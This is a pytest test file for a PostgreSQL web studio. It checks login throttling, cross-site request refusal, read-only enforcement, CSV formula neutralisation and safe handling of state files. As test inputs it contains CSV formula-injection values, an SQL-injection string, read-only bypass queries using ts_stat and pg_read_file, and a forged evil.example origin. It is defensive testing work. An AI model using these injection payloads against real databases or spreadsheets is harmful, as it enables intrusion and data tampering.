    assert split_statements("select 1 as a$b$; select 2") == ["select 1 as a$b$", "select 2"]
    assert split_statements("select 1 as é$b$; select 2") == ["select 1 as é$b$", "select 2"]
    assert split_statements("select 1 --x\r; select 2\n") == ["select 1 --x", "select 2"]
    assert split_statements("select $é$a;b$é$") == ["select $é$a;b$é$"]
    # A chunk of only comments is not a statement, whatever the comment style.
    assert split_statements("select 1; /* only */ -- also\r") == ["select 1"]


def test_repeated_failed_logins_are_throttled_per_client(
    pg_url: str, driver: PostgresDriver, monkeypatch: pytest.MonkeyPatch
) -> None:
    # SS4: a remote bind is reachable from anywhere, so a guessed token must not be
    # brute-forceable at network speed. B7: the throttle is per client, so an attacker
    # cannot lock the real user out. B34: a throttled client is refused even with the right
    # credential; otherwise the throttle did not slow guessing at all (a hit still got 200).
    monkeypatch.setattr(server, "LOGIN_MAX_FAILURES", 3)
    wrong = {"Authorization": "Bearer no"}
    with (
        make_client(pg_url, address="10.0.0.66") as attacker,
        make_client(pg_url, address="10.0.0.7") as user,
    ):
        for guess in range(3):
            response = attacker.get("/api/meta", headers={"Authorization": f"Bearer {guess}"})
            assert response.status_code == 401
        blocked = attacker.get("/api/meta", headers=wrong)
        assert blocked.status_code == 429
        assert int(blocked.headers["retry-after"]) >= 1
        # A correct guess from the throttled client is refused too.
        assert attacker.get("/api/meta", headers=AUTH).status_code == 429
        # Another client is not affected by the attacker's failures...
        assert user.get("/api/meta", headers=AUTH).status_code == 200
        assert user.get("/api/meta", headers=wrong).status_code == 401
        # ...and its successes do not reset the attacker's count.
        assert attacker.get("/api/meta", headers=wrong).status_code == 429


def test_failure_table_is_bounded(monkeypatch: pytest.MonkeyPatch) -> None:
    # B7: one entry per client address, so a spray from many addresses must not grow it
    # without limit; the oldest entries are dropped first.
    monkeypatch.setattr(server, "LOGIN_MAX_CLIENTS", 4)

    async def app(scope: Scope, receive: Receive, send: Send) -> None: ...

    guard = server._Guard(app, "t" * 32, None)
    for i in range(10):
        guard._record_failure(f"10.0.0.{i}", b"Bearer x")
    assert list(guard._failures) == [f"10.0.0.{i}" for i in range(6, 10)]


async def test_a_column_named_like_the_row_alias(pg_url: str, driver: PostgresDriver) -> None:
    # B33: `to_jsonb(t)` read a column named "t" instead of the row alias, so listing,
    # export, insert and update broke on such a table.
    async with driver.acquire() as conn:
        await conn.execute("DROP TABLE IF EXISTS public.alias_clash", [])
        await conn.execute(
            "CREATE TABLE public.alias_clash (id int GENERATED ALWAYS AS IDENTITY PRIMARY KEY, "
            "t text)",
            [],
        )
    base = "/api/tables/public/alias_clash"
    try:
        with make_client(pg_url) as client:
            created = client.post(f"{base}/rows", json={"values": {"t": "x"}}, headers=AUTH)
            assert created.status_code in (200, 201), created.text
            listed = client.get(f"{base}/rows", headers=AUTH)
            assert listed.status_code == 200, listed.text
            exported = client.get(f"{base}/export", params={"format": "json"}, headers=AUTH)
            assert exported.status_code == 200
            assert [row["t"] for row in exported.json()] == ["x"]
    finally:
        async with driver.acquire() as conn:
            await conn.execute("DROP TABLE public.alias_clash", [])


def test_a_web_page_cannot_lock_out_a_local_studio(
    pg_url: str, driver: PostgresDriver, monkeypatch: pytest.MonkeyPatch
) -> None:
    # B35: on a loopback bind every client is 127.0.0.1, so a web page the user visits could
    # send wrong-credential requests through the browser and trip the throttle for the real
    # user. Cross-site browser requests are refused before the credential check and are not
    # counted as failures.
    monkeypatch.setattr(server, "LOGIN_MAX_FAILURES", 3)
    page_requests = [
        {"Sec-Fetch-Site": "cross-site"},
        {"Sec-Fetch-Site": "same-site"},
        {"Origin": "http://evil.example"},
    ]
    with make_client(pg_url, address="127.0.0.1") as client:
        for headers in page_requests * 3:
            for method in ("GET", "POST"):
                response = client.request(method, "/api/meta", headers=headers)
                assert response.status_code == 403, (method, headers)
        assert client.get("/api/meta", headers=AUTH).status_code == 200


def test_only_new_guesses_count_toward_the_throttle(
    pg_url: str, driver: PostgresDriver, monkeypatch: pytest.MonkeyPatch
) -> None:
    # B68: a tab still holding an old token re-sends it on every reload, two requests each.
    # On loopback the real user shares the address, so five reloads locked them out.
    monkeypatch.setattr(server, "LOGIN_MAX_FAILURES", 3)
    stale = {"Authorization": "Bearer old-token-from-the-last-run"}
    with make_client(pg_url, address="127.0.0.1") as client:
        for _ in range(10):
            assert client.get("/api/meta", headers=stale).status_code == 401
            assert client.get("/api/meta").status_code == 401  # no credential at all
        assert client.get("/api/meta", headers=AUTH).status_code == 200


def test_same_origin_requests_pass_without_an_origin_setting(
    pg_url: str, driver: PostgresDriver
) -> None:
    # B72: a remote bind without MIZZLE_STUDIO_ORIGIN accepts the origin of the Host the
    # request was sent to, and still refuses any other.
    with make_client(pg_url) as client:
        same = {**AUTH, "Origin": "http://testserver"}
        assert client.post("/api/sql", json={"sql": "select 1"}, headers=same).status_code == 200
        other = {**AUTH, "Origin": "http://studio.evil"}
        assert client.post("/api/sql", json={"sql": "select 1"}, headers=other).status_code == 403


def test_read_only_checks_the_login_role_too(pg_url: str, ro_url: str) -> None:
    # B69: a superuser whose ALTER ROLE ... SET role starts it as a plain role passed the
    # check, then set_config('role', 'none', false) made it a superuser again.
    sup = "mizzle_studio_sup"
    with make_client(pg_url) as admin:
        admin.post(
            "/api/sql",
            json={
                "sql": f"drop role if exists {sup}; "
                f"create role {sup} superuser login password 'sup'; "
                f"alter role {sup} set role = {RO_ROLE}"
            },
            headers=AUTH,
        )
        try:
            parts = urlsplit(pg_url)
            url = urlunsplit(parts._replace(netloc=f"{sup}:sup@{parts.hostname}:{parts.port}"))
            with (
                pytest.raises(MigrationError, match="superuser"),
                make_client(url, read_only=True),
            ):
                pass
        finally:
            admin.post("/api/sql", json={"sql": f"drop role {sup}"}, headers=AUTH)


def test_rows_keep_numbers_a_browser_cannot_hold(client: TestClient) -> None:
    # B71: rows were decoded through float, so numeric(40,20) came back rounded.
    big = "12345678901234567890.12345678901234567890"
    client.post(
        "/api/sql",
        json={
            "sql": "drop table if exists st_num; "
            "create table st_num (id int primary key, n numeric(40,20), b bigint, f float8); "
            f"insert into st_num values (1, {big}, 9007199254740993, 1.5)"
        },
        headers=AUTH,
    )
    [row] = client.get("/api/tables/public/st_num/rows", headers=AUTH).json()["rows"]
    assert row == {"id": 1, "n": big, "b": "9007199254740993", "f": 1.5}
    exported = client.get(
        "/api/tables/public/st_num/export", params={"format": "json"}, headers=AUTH
    ).text
    assert big in exported
    assert "9007199254740993" in exported
    csv_text = client.get(
        "/api/tables/public/st_num/export", params={"format": "csv"}, headers=AUTH
    ).text
    assert big in csv_text


def test_csv_type_check_is_not_fooled_by_a_schema_name(client: TestClient) -> None:
    # B73: a domain "date".note over text started with "date", so its formula exported raw.
    client.post(
        "/api/sql",
        json={
            "sql": 'drop table if exists st_dom; drop schema if exists "date" cascade; '
            'create schema "date"; create domain "date".note as text; '
            'create table st_dom (id int primary key, v "date".note); '
            "insert into st_dom values (1, '=cmd')"
        },
        headers=AUTH,
    )
    text = client.get(
        "/api/tables/public/st_dom/export", params={"format": "csv"}, headers=AUTH
    ).text
    assert list(csv.reader(io.StringIO(text)))[1] == ["1", "'=cmd"]
    client.post(
        "/api/sql", json={"sql": 'drop table st_dom; drop schema "date" cascade'}, headers=AUTH
    )


def test_ddl_default_refuses_a_backslash() -> None:
    # B74: with standard_conforming_strings = off the server reads \' as an escaped quote.
    import mizzle.studio.ddl as ddl

    assert not ddl._DEFAULT.fullmatch("'\\' + ' ; create table pwned(); --'")
    assert ddl._DEFAULT.fullmatch("'it''s'")


def test_read_only_refuses_functions_that_run_a_query_string(ro_url: str) -> None:
    # C2: ts_stat() runs its argument as SQL, so a blocked call hid inside the string.
    with make_client(ro_url, read_only=True) as client:
        for sql in (
            "select * from ts_stat('select to_tsvector(pg_terminate_' || 'backend(1)::text)')",
            "select ts_rewrite('a'::tsquery, 'select 1')",
            "select cursor_to_xml('c', 1, true, false, '')",
        ):
            response = client.post("/api/sql", json={"sql": sql}, headers=AUTH)
            assert response.status_code == 403, (sql, response.text)


async def test_read_only_refuses_a_direct_grant_on_a_server_function(
    pg_url: str, ro_url: str
) -> None:
    # C2: GRANT EXECUTE ON pg_read_file gives a plain role the server role's ability.
    with make_client(pg_url) as admin:
        grant = f"grant execute on function pg_read_file(text) to {RO_ROLE}"
        admin.post("/api/sql", json={"sql": grant}, headers=AUTH)
        try:
            assert "EXECUTE on pg_read_file()" in await server.privileged_roles(
                PostgresDialect(), ro_url
            )
        finally:
            revoke = f"revoke execute on function pg_read_file(text) from {RO_ROLE}"
            admin.post("/api/sql", json={"sql": revoke}, headers=AUTH)
    assert await server.privileged_roles(PostgresDialect(), ro_url) == []


def test_an_empty_bearer_is_not_a_failed_login(
    pg_url: str, driver: PostgresDriver, monkeypatch: pytest.MonkeyPatch
) -> None:
    # C3: the UI behind --auth sent "Bearer " with no token; it must not count as a guess.
    monkeypatch.setattr(server, "LOGIN_MAX_FAILURES", 2)
    with make_client(pg_url, address="10.0.0.9") as client:
        for _ in range(5):
            assert client.get("/api/meta", headers={"Authorization": "Bearer "}).status_code == 401
        assert client.get("/api/meta", headers=AUTH).status_code == 200


def test_values_are_checked_by_the_column_not_cut_by_a_cast(client: TestClient) -> None:
    # C4: CAST($1 AS varchar(5)) cut "qwertyuiop" to "qwert", and a key filter matched and
    # deleted the wrong row.
    client.post(
        "/api/sql",
        json={
            "sql": "drop table if exists st_mod; "
            "create table st_mod (code varchar(3) primary key, amount numeric(5,2), "
            "flag char(2), bits bit(3)); insert into st_mod values ('abc', 1, 'ab', '101')"
        },
        headers=AUTH,
    )
    rows = "/api/tables/public/st_mod/rows"
    too_long = client.post(rows, json={"values": {"code": "qwertyuiop"}}, headers=AUTH)
    # S9: a 22xxx error shows the server's message.
    assert too_long.status_code == 400 and "value too long" in too_long.text
    filtered = client.get(
        rows,
        params={"filters": json.dumps([{"column": "code", "op": "eq", "value": "abcZZZ"}])},
        headers=AUTH,
    ).json()
    assert filtered["rows"] == []
    deleted = client.request("DELETE", rows, json={"keys": [{"code": "abcZZZ"}]}, headers=AUTH)
    assert deleted.json() == {"deleted": 0}
    # Unmodified char and bit mean length 1: they must not cut either.
    ok = client.post(
        rows, json={"values": {"code": "xyz", "flag": "cd", "bits": "011"}}, headers=AUTH
    )
    assert ok.status_code == 201, ok.text
    assert ok.json()["row"]["flag"] == "cd" and ok.json()["row"]["bits"] == "011"


def test_console_reads_at_most_the_rows_it_shows(client: TestClient) -> None:
    # C5: every row was loaded before keeping 1000. C9: duplicate column names merged, and
    # a bigint above 2**53 was a JSON number a browser rounds.
    big = client.post(
        "/api/sql", json={"sql": "select g from generate_series(1, 5000) g"}, headers=AUTH
    ).json()
    assert big["truncated"] is True and big["count"] == 1000 and len(big["rows"]) == 1000
    dup = client.post(
        "/api/sql",
        json={"sql": "select 1 as a, 2 as a, 9007199254740993::bigint as b"},
        headers=AUTH,
    ).json()
    assert dup["columns"] == ["a", "a", "b"]
    assert dup["rows"] == [[1, 2, "9007199254740993"]]
    # Statements that are not queries still run, outside any cursor.
    done = client.post(
        "/api/sql",
        json={"sql": "create temp table st_t (x int); insert into st_t values (1) returning x"},
        headers=AUTH,
    ).json()
    assert done["results"][1]["rows"] == [[1]]


def test_two_studios_keep_each_others_queries(
    pg_url: str, driver: PostgresDriver, tmp_path: Path
) -> None:
    state = tmp_path / "studio.json"
    with make_client(pg_url, state_path=state) as one, make_client(pg_url, state_path=state) as two:
        one.put("/api/queries/saved/top", json={"sql": "select 42"}, headers=AUTH)
        two.post("/api/sql", json={"sql": "select 1"}, headers=AUTH)
        two.put("/api/queries/saved/low", json={"sql": "select 0"}, headers=AUTH)
        one.request("DELETE", "/api/queries/saved/top", headers=AUTH)
        saved = two.get("/api/queries/saved", headers=AUTH).json()["saved"]
    assert "top" in {q["name"] for q in saved}  # it reads the file at its next change
    assert json.loads(state.read_text())["saved"] == {"low": "select 0"}
    assert [p.name for p in tmp_path.iterdir() if p.name.startswith("studio")] == ["studio.json"]


def test_a_float_keeps_its_digits_when_the_database_shows_fewer(
    pg_url: str, client: TestClient
) -> None:
    def run(statement: str) -> dict[str, Any]:
        return client.post("/api/sql", json={"sql": statement}, headers=AUTH).json()

    run("drop table if exists st_floats; create table st_floats (v float8 primary key, n int)")
    run("insert into st_floats values (0.1::float8 + 0.2, 1)")
    name = urlsplit(pg_url).path.strip("/")
    run(f'alter database "{name}" set extra_float_digits = 0')
    try:
        with make_client(pg_url) as other:
            path = "/api/tables/public/st_floats/rows"
            [row] = other.get(path, headers=AUTH).json()["rows"]
            assert row["v"] == 0.1 + 0.2
            change = {"key": {"v": row["v"]}, "values": {"n": "2"}}
            assert other.patch(path, json=change, headers=AUTH).status_code == 200
    finally:
        run(f'alter database "{name}" reset extra_float_digits; drop table st_floats')


def test_contains_with_a_nondeterministic_collation(client: TestClient) -> None:
    def run(statement: str) -> dict[str, Any]:
        return client.post("/api/sql", json={"sql": statement}, headers=AUTH).json()

    run("drop table if exists st_ci; drop collation if exists st_nocase")
    run(
        "create collation st_nocase (provider = icu, locale = 'und-u-ks-level2', "
        "deterministic = false); create table st_ci (id int primary key, v text collate st_nocase);"
        "insert into st_ci values (1, 'Hello'), (2, 'Bye')"
    )
    try:
        filters = json.dumps([{"column": "v", "op": "ilike", "value": "%ELL%"}])
        got = client.get(
            "/api/tables/public/st_ci/rows", params={"filters": filters}, headers=AUTH
        ).json()
        assert [r["id"] for r in got["rows"]] == [1], got
    finally:
        run("drop table st_ci; drop collation st_nocase")


def test_contains_keeps_the_collation_of_a_column(pg_url: str) -> None:
    async def prepare() -> None:
        async with await Database.connect(pg_url) as db:
            await db.execute(raw_sql("DROP DATABASE IF EXISTS st_plain_c"))
            await db.execute(raw_sql("CREATE DATABASE st_plain_c TEMPLATE template0 LOCALE 'C'"))

    asyncio.run(prepare())
    with make_client(pg_url.rpartition("/")[0] + "/st_plain_c") as client:
        statement = (
            "drop table if exists st_co; "
            'create table st_co (id int primary key, v text collate "en-x-icu"); '
            "insert into st_co values (1, 'ÉCOLE')"
        )
        client.post("/api/sql", json={"sql": statement}, headers=AUTH)
        filters = json.dumps([{"column": "v", "op": "ilike", "value": "%école%"}])
        got = client.get(
            "/api/tables/public/st_co/rows", params={"filters": filters}, headers=AUTH
        ).json()
        assert [r["id"] for r in got["rows"]] == [1], got  # the C locale folds only ASCII


def test_a_state_file_that_cannot_be_saved_loses_no_queries(
    pg_url: str, driver: PostgresDriver, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    state = tmp_path / "studio.json"
    with make_client(pg_url, state_path=state) as client:
        client.put("/api/queries/saved/old", json={"sql": "select 1"}, headers=AUTH)

        def full(*_: object) -> None:
            raise OSError("No space left on device")

        monkeypatch.setattr(Path, "replace", full)
        client.put("/api/queries/saved/new", json={"sql": "select 2"}, headers=AUTH)
        client.post("/api/sql", json={"sql": "select 3"}, headers=AUTH)
        saved = client.get("/api/queries/saved", headers=AUTH).json()["saved"]
    assert {q["name"] for q in saved} == {"old", "new"}


def test_a_save_after_a_failed_one_keeps_what_another_studio_saved(
    pg_url: str, driver: PostgresDriver, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    state = tmp_path / "studio.json"

    def put(client: TestClient, name: str) -> None:
        client.put(f"/api/queries/saved/{name}", json={"sql": "select 1"}, headers=AUTH)

    def full(*_: object) -> None:
        raise OSError("No space left on device")

    with make_client(pg_url, state_path=state) as one, make_client(pg_url, state_path=state) as two:
        put(one, "a")
        put(one, "gone")
        with monkeypatch.context() as patch:
            patch.setattr(Path, "replace", full)
            put(one, "b")
            one.request("DELETE", "/api/queries/saved/gone", headers=AUTH)
            assert not [p for p in tmp_path.iterdir() if p.name.startswith("studio.json.")]
        put(two, "c")
        put(one, "d")
    assert set(json.loads(state.read_text())["saved"]) == {"a", "b", "c", "d"}


def test_a_state_file_that_cannot_be_read_is_kept(
    pg_url: str, driver: PostgresDriver, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    state = tmp_path / "studio.json"
    state.write_text(json.dumps({"saved": {"keep": "select 1"}}))
    read = Path.read_text

    def denied(self: Path, *args: Any, **kwargs: Any) -> str:
        if self == state:
            raise PermissionError(13, "Permission denied")
        return read(self, *args, **kwargs)

    def save(name: str) -> None:
        with make_client(pg_url, state_path=state) as client:
            client.put(f"/api/queries/saved/{name}", json={"sql": "select 2"}, headers=AUTH)

    with monkeypatch.context() as patch:
        patch.setattr(Path, "read_text", denied)
        save("lost")
    assert json.loads(state.read_text())["saved"] == {"keep": "select 1"}
    save("new")
    assert set(json.loads(state.read_text())["saved"]) == {"keep", "new"}
    typo = '{"saved": {"keep": "select 1"},}'  # a mistake in an edit by hand
    state.write_text(typo)
    save("next")
    assert (tmp_path / "studio.json.bad").read_text() == typo


def test_the_state_is_never_written_through_a_symlink(
    pg_url: str, driver: PostgresDriver, tmp_path: Path
) -> None:
    # A project from someone else can hold links to files of the user.
    folder = tmp_path / ".mizzle"
    folder.mkdir()
    settings, other, missing = (tmp_path / n for n in ("settings.json", "other", "missing"))
    settings.write_text('{"mine": 1}')
    other.write_text("mine")
    state = folder / "studio.json"
    state.symlink_to(settings)
    (folder / f"studio.json.{os.getpid()}").symlink_to(other)
    (folder / ".gitignore").symlink_to(missing)
    with make_client(pg_url, state_path=state) as client:
        client.put("/api/queries/saved/a", json={"sql": "select 1"}, headers=AUTH)
    assert settings.read_text() == '{"mine": 1}' and other.read_text() == "mine"
    assert not missing.exists()
    assert not state.is_symlink() and set(json.loads(state.read_text())["saved"]) == {"a"}


def test_a_state_folder_that_is_a_link_is_not_used(
    pg_url: str, driver: PostgresDriver, tmp_path: Path, caplog: pytest.LogCaptureFixture
) -> None:
    outside = tmp_path / "outside"
    outside.mkdir()
    (outside / "studio.json").write_text('{"mine": 1}')
    folder = tmp_path / ".mizzle"
    folder.symlink_to(outside, target_is_directory=True)
    with make_client(pg_url, state_path=folder / "studio.json") as client:
        client.put("/api/queries/saved/a", json={"sql": "select 1"}, headers=AUTH)
        assert client.get("/api/queries/saved", headers=AUTH).json()  # in memory
    assert [p.name for p in outside.iterdir()] == ["studio.json"]
    assert (outside / "studio.json").read_text() == '{"mine": 1}'
    assert "is a link" in caplog.text


def test_contains_after_a_collation_changed_outside_studio(pg_url: str, client: TestClient) -> None:
    def run(statement: str) -> None:
        assert client.post("/api/sql", json={"sql": statement}, headers=AUTH).status_code == 200

    async def outside(url: str) -> None:
        async with await Database.connect(url) as db:
            await db.execute(raw_sql("ALTER TABLE st_late ALTER v TYPE text COLLATE st_late_ci"))

    run("drop table if exists st_late; drop collation if exists st_late_ci")
    run(
        "create collation st_late_ci (provider = icu, locale = 'und-u-ks-level2', "
        "deterministic = false); create table st_late (id int primary key, v text);"
        "insert into st_late values (1, 'Hello')"
    )
    try:
        path = "/api/tables/public/st_late/rows"
        filters = '[{"column":"v","op":"ilike","value":"%ELL%"}]'
        assert client.get(path, headers=AUTH).status_code == 200
        asyncio.run(outside(pg_url))
        got = client.get(path, params={"filters": filters}, headers=AUTH).json()
        assert [r["id"] for r in got["rows"]] == [1], got
    finally:
        run("drop table st_late; drop collation st_late_ci")


def test_studio_state_file_is_private(pg_url: str, driver: PostgresDriver, tmp_path: Path) -> None:
    # C6: the history (passwords included) was written world-readable, and not ignored.
    state = tmp_path / ".mizzle" / "studio.json"
    with make_client(pg_url, state_path=state) as client:
        client.post("/api/sql", json={"sql": "select 1"}, headers=AUTH)
    assert state.stat().st_mode & 0o777 == 0o600
    assert "*" in (tmp_path / ".mizzle" / ".gitignore").read_text()


def test_a_failed_export_is_an_error_not_a_short_file(client: TestClient) -> None:
    # C7: a bad filter gave 200 with only the CSV header (or "[" for JSON).
    bad = json.dumps([{"column": "id", "op": "eq", "value": "abc"}])
    for fmt in ("csv", "json"):
        response = client.get(
            "/api/tables/public/users/export",
            params={"format": fmt, "filters": bad},
            headers=AUTH,
        )
        assert response.status_code == 400, (fmt, response.text)
    # A JSON export with several batches is still one valid array.
    client.post(
        "/api/sql",
        json={
            "sql": "drop table if exists st_many; create table st_many (id int primary key); "
            "insert into st_many select generate_series(1, 2500)"
        },
        headers=AUTH,
    )
    text = client.get(
        "/api/tables/public/st_many/export", params={"format": "json"}, headers=AUTH
    ).text
    assert len(json.loads(text)) == 2500


def test_drop_table_drops_the_table_it_checked(client: TestClient) -> None:
    # C8: "table" was checked and "name" dropped, so hidden tables could be dropped.
    preview = client.post(
        "/api/ddl/preview",
        json={"operation": "drop_table", "schema": "public", "table": "users", "name": "nosuch"},
        headers=AUTH,
    )
    assert preview.status_code == 400 and "does not exist" in preview.text


def test_json_and_numeric_cells_keep_their_exact_text(client: TestClient) -> None:
    # S1: big or precise numbers inside jsonb came back as strings, and an edit wrote the
    # strings back. S2: jsonb "42" saved unchanged became the number 42. S3: CSV and the
    # grid showed numeric 1.50 as 1.5.
    client.post(
        "/api/sql",
        json={
            "sql": "drop table if exists st_json; create table st_json (id int primary key, "
            "j jsonb, s jsonb, n numeric(6,2), ns numeric[]); insert into st_json values "
            """(1, '{"big": 12345678901234567890, "p": 0.1000000000000000055511151231257827,"""
            """ "x": 1}', '"42"', 1.50, '{1.50,2}')"""
        },
        headers=AUTH,
    )
    rows = "/api/tables/public/st_json/rows"
    [row] = client.get(rows, headers=AUTH).json()["rows"]
    assert (
        row["j"]
        == '{"p": 0.1000000000000000055511151231257827, "x": 1, "big": 12345678901234567890}'
    )
    assert row["s"] == '"42"' and row["n"] == "1.50" and row["ns"] == "{1.50,2}"
    edited = row["j"].replace('"x": 1', '"x": 2')
    saved = client.patch(
        rows, json={"key": {"id": 1}, "values": {"j": edited, "s": row["s"]}}, headers=AUTH
    )
    assert saved.status_code == 200, saved.text
    check = client.post(
        "/api/sql",
        json={
            "sql": "select jsonb_typeof(j->'big'), jsonb_typeof(j->'p'), jsonb_typeof(s) "
            "from st_json"
        },
        headers=AUTH,
    ).json()
    assert check["rows"] == [["number", "number", "string"]]
    text = client.get("/api/tables/public/st_json/export", headers=AUTH).text
    [header, line] = list(csv.reader(io.StringIO(text)))
    assert dict(zip(header, line, strict=True))["n"] == "1.50"
    assert dict(zip(header, line, strict=True))["s"] == '"42"'
    exported = client.get(
        "/api/tables/public/st_json/export", params={"format": "json"}, headers=AUTH
    ).text
    assert '"big": 12345678901234567890' in exported


def test_negative_scale_numeric_keys_are_not_rounded(client: TestClient) -> None:
    # S4: numeric(5,-2) kept its modifier in the cast, so 1250 rounded to 1300 and the
    # DELETE removed that row.
    made = client.post(
        "/api/sql",
        json={
            "sql": "drop table if exists st_neg; create table st_neg (k numeric(5,-2) "
            "primary key); insert into st_neg values (1200), (1300)"
        },
        headers=AUTH,
    )
    if "error" in made.json():  # a negative scale needs PostgreSQL 15
        pytest.skip(made.json()["error"])
    rows = "/api/tables/public/st_neg/rows"
    deleted = client.request("DELETE", rows, json={"keys": [{"k": "1250"}]}, headers=AUTH)
    assert deleted.json() == {"deleted": 0}
    assert client.get(rows, headers=AUTH).json()["total"] == 2


def test_a_slash_in_a_table_name_is_routed(client: TestClient) -> None:
    # S5: %2F was decoded before routing, so "a/b" fell through to a 404.
    client.post(
        "/api/sql",
        json={"sql": 'drop table if exists "st/a"; create table "st/a" (id int primary key)'},
        headers=AUTH,
    )
    client.get("/api/tables", headers=AUTH)  # load the snapshot
    response = client.get("/api/tables/public/st%2Fa/rows", headers=AUTH)
    assert response.status_code == 200, response.text
    assert response.json()["total"] == 0


def test_console_reads_every_statement_through_a_cursor(
    client: TestClient, monkeypatch: pytest.MonkeyPatch
) -> None:
    # S6: only statements starting with SELECT/WITH/VALUES/TABLE used the cursor, so
    # "(select ...)", FETCH ALL and INSERT ... RETURNING loaded every row.
    from mizzle.dialects.postgres.driver import PostgresConnection

    fetched: list[str] = []
    original = PostgresConnection.fetch

    async def spy(self: PostgresConnection, sql: str, *args: Any, **kwargs: Any) -> Any:
        fetched.append(sql)
        return await original(self, sql, *args, **kwargs)

    monkeypatch.setattr(PostgresConnection, "fetch", spy)
    for sql in (
        "(select g from generate_series(1, 5000) g)",
        "create temp table st_c (g int); insert into st_c select generate_series(1, 5000) "
        "returning g",
    ):
        result = client.post("/api/sql", json={"sql": sql}, headers=AUTH).json()
        last = result["results"][-1] if "results" in result else result
        assert last["truncated"] is True and last["count"] == 1000
    # A DECLARE returns no rows; its FETCH is limited (S4-4).
    assert not [s for s in fetched if "5000" in s and not s.startswith("DECLARE")]
    # Statements that cannot run in a transaction block still run.
    vacuum = client.post("/api/sql", json={"sql": "vacuum"}, headers=AUTH)
    assert vacuum.status_code == 200, vacuum.text


def test_read_only_keeps_saved_queries_and_history_untouched(
    pg_url: str, ro_url: str, driver: PostgresDriver, tmp_path: Path
) -> None:
    """S15: read-only Studio may not write saved queries or history, nor read the
    read-write history; an empty saved-query name is refused."""
    state = tmp_path / "studio.json"
    with make_client(pg_url, state_path=state) as client:
        blank = client.put("/api/queries/saved/%20", json={"sql": "select 1"}, headers=AUTH)
        assert blank.status_code == 400
        client.put("/api/queries/saved/top", json={"sql": "select 42"}, headers=AUTH)
        client.post("/api/sql", json={"sql": "select 'rw secret'"}, headers=AUTH)
    before = state.read_text()
    with make_client(ro_url, read_only=True, state_path=state) as client:
        assert client.get("/api/queries/history", headers=AUTH).json()["history"] == []
        put = client.put("/api/queries/saved/x", json={"sql": "select 1"}, headers=AUTH)
        assert put.status_code == 403
        assert client.delete("/api/queries/saved/top", headers=AUTH).status_code == 403
        client.post("/api/sql", json={"sql": "select 1"}, headers=AUTH)
        assert client.get("/api/queries/saved", headers=AUTH).json()["saved"] == [
            {"name": "top", "sql": "select 42"}
        ]
    assert state.read_text() == before


def _sql(client: TestClient, sql: str) -> None:
    response = client.post("/api/sql", json={"sql": sql}, headers=AUTH)
    assert response.status_code == 200, response.text


def test_csv_keeps_signed_values_of_domain_columns(client: TestClient) -> None:
    # S7: a domain over numeric/interval read as text, so -5 exported as '-5.
    _sql(
        client,
        "drop table if exists st_sdom; drop domain if exists st_amt2, st_amt, st_span; "
        "create domain st_amt as numeric; create domain st_amt2 as st_amt; "
        "create domain st_span as interval; "
        "create table st_sdom (id int primary key, a st_amt, b st_amt2, c st_span); "
        "insert into st_sdom values (1, -5, -1.5, '-1 day')",
    )
    text = client.get("/api/tables/public/st_sdom/export", headers=AUTH).text
    assert list(csv.reader(io.StringIO(text)))[1] == ["1", "-5", "-1.5", "-1 days"]


def test_data_errors_show_the_server_message(client: TestClient) -> None:
    # S9: a class-22 error (invalid input syntax) came back as "invalid value (value hidden)".
    _sql(client, "drop table if exists st_bad; create table st_bad (id int primary key)")
    response = client.post(
        "/api/tables/public/st_bad/rows", json={"values": {"id": "abc"}}, headers=AUTH
    )
    assert response.status_code == 400
    assert response.json()["error"] == 'invalid input syntax for type integer: "abc"'


def test_csv_header_is_formula_safe(client: TestClient) -> None:
    # S10: a column named "=cmd()" went out raw in the header row.
    _sql(client, 'drop table if exists st_head; create table st_head (id int, "=cmd()" int)')
    text = client.get("/api/tables/public/st_head/export", headers=AUTH).text
    assert next(csv.reader(io.StringIO(text))) == ["id", "'=cmd()"]


def test_paging_by_a_non_unique_column_sees_every_row(client: TestClient) -> None:
    # S13: ORDER BY a column full of ties had no tie-breaker, so pages repeated rows.
    _sql(
        client,
        "drop table if exists st_tie; create table st_tie (id int primary key, g int); "
        "insert into st_tie select i, 0 from generate_series(1, 30) i",
    )
    seen: list[int] = []
    for offset in range(0, 30, 3):
        page = client.get(
            "/api/tables/public/st_tie/rows",
            params={"order": "g", "limit": "3", "offset": str(offset)},
            headers=AUTH,
        ).json()
        seen += [row["id"] for row in page["rows"]]
    assert seen == list(range(1, 31))


def test_insert_skipped_by_a_trigger_is_reported(client: TestClient) -> None:
    # S14: a BEFORE trigger returning NULL left RETURNING empty, and the insert was a 500.
    _sql(
        client,
        "drop table if exists st_skip; create table st_skip (id int primary key); "
        "create or replace function st_skip_fn() returns trigger language plpgsql "
        "as 'begin return null; end'; "
        "create trigger st_skip_tr before insert on st_skip "
        "for each row execute function st_skip_fn()",
    )
    response = client.post(
        "/api/tables/public/st_skip/rows", json={"values": {"id": 1}}, headers=AUTH
    )
    assert response.status_code == 409
    assert "no row was inserted" in response.json()["error"]


def _rows(client: TestClient, table: str, **params: str) -> list[dict[str, Any]]:
    response = client.get(f"/api/tables/public/{table}/rows", params=params, headers=AUTH)
    assert response.status_code == 200, response.text
    return response.json()["rows"]


def _query(client: TestClient, sql: str) -> list[list[Any]]:
    response = client.post("/api/sql", json={"sql": sql}, headers=AUTH)
    assert response.status_code == 200, response.text
    return response.json()["rows"]


@pytest.mark.parametrize(
    ("decl", "literal", "grid", "cell"),
    [
        # S4-5: a domain over numeric lost its zeros, one over jsonb its big numbers.
        ("numeric(30,10)", "1.50", "1.5000000000", None),
        ("jsonb", """'{"big": 12345678901234567890}'""", '{"big": 12345678901234567890}', None),
        # S4-1: a JSON string came out of a json domain as a bare formula.
        ("json", """'"=HYPERLINK(1)"'""", '"=HYPERLINK(1)"', None),
        ("jsonb", """'"=1+1"'""", '"=1+1"', None),
        # S4-6: a domain whose name needs quotes kept its CSV sign prefix.
        ("numeric", "-2", "-2", None),
        ("interval", "'-1 day'", "-1 days", None),
        # An array of a domain, and a domain over an array.
        ("jsonb[]", """array['{"a": 1}'::jsonb]""", '{"{\\"a\\": 1}"}', None),
        ("numeric(4,2)[]", "'{1.50}'", "{1.50}", None),
        # Text is still neutralised.
        ("text", "'=1+1'", "=1+1", "'=1+1"),
    ],
)
@pytest.mark.parametrize("name", ["st_basedom", '"St Base Dom"'])
def test_a_domain_behaves_like_its_base_type(
    client: TestClient, decl: str, literal: str, grid: str, cell: str | None, name: str
) -> None:
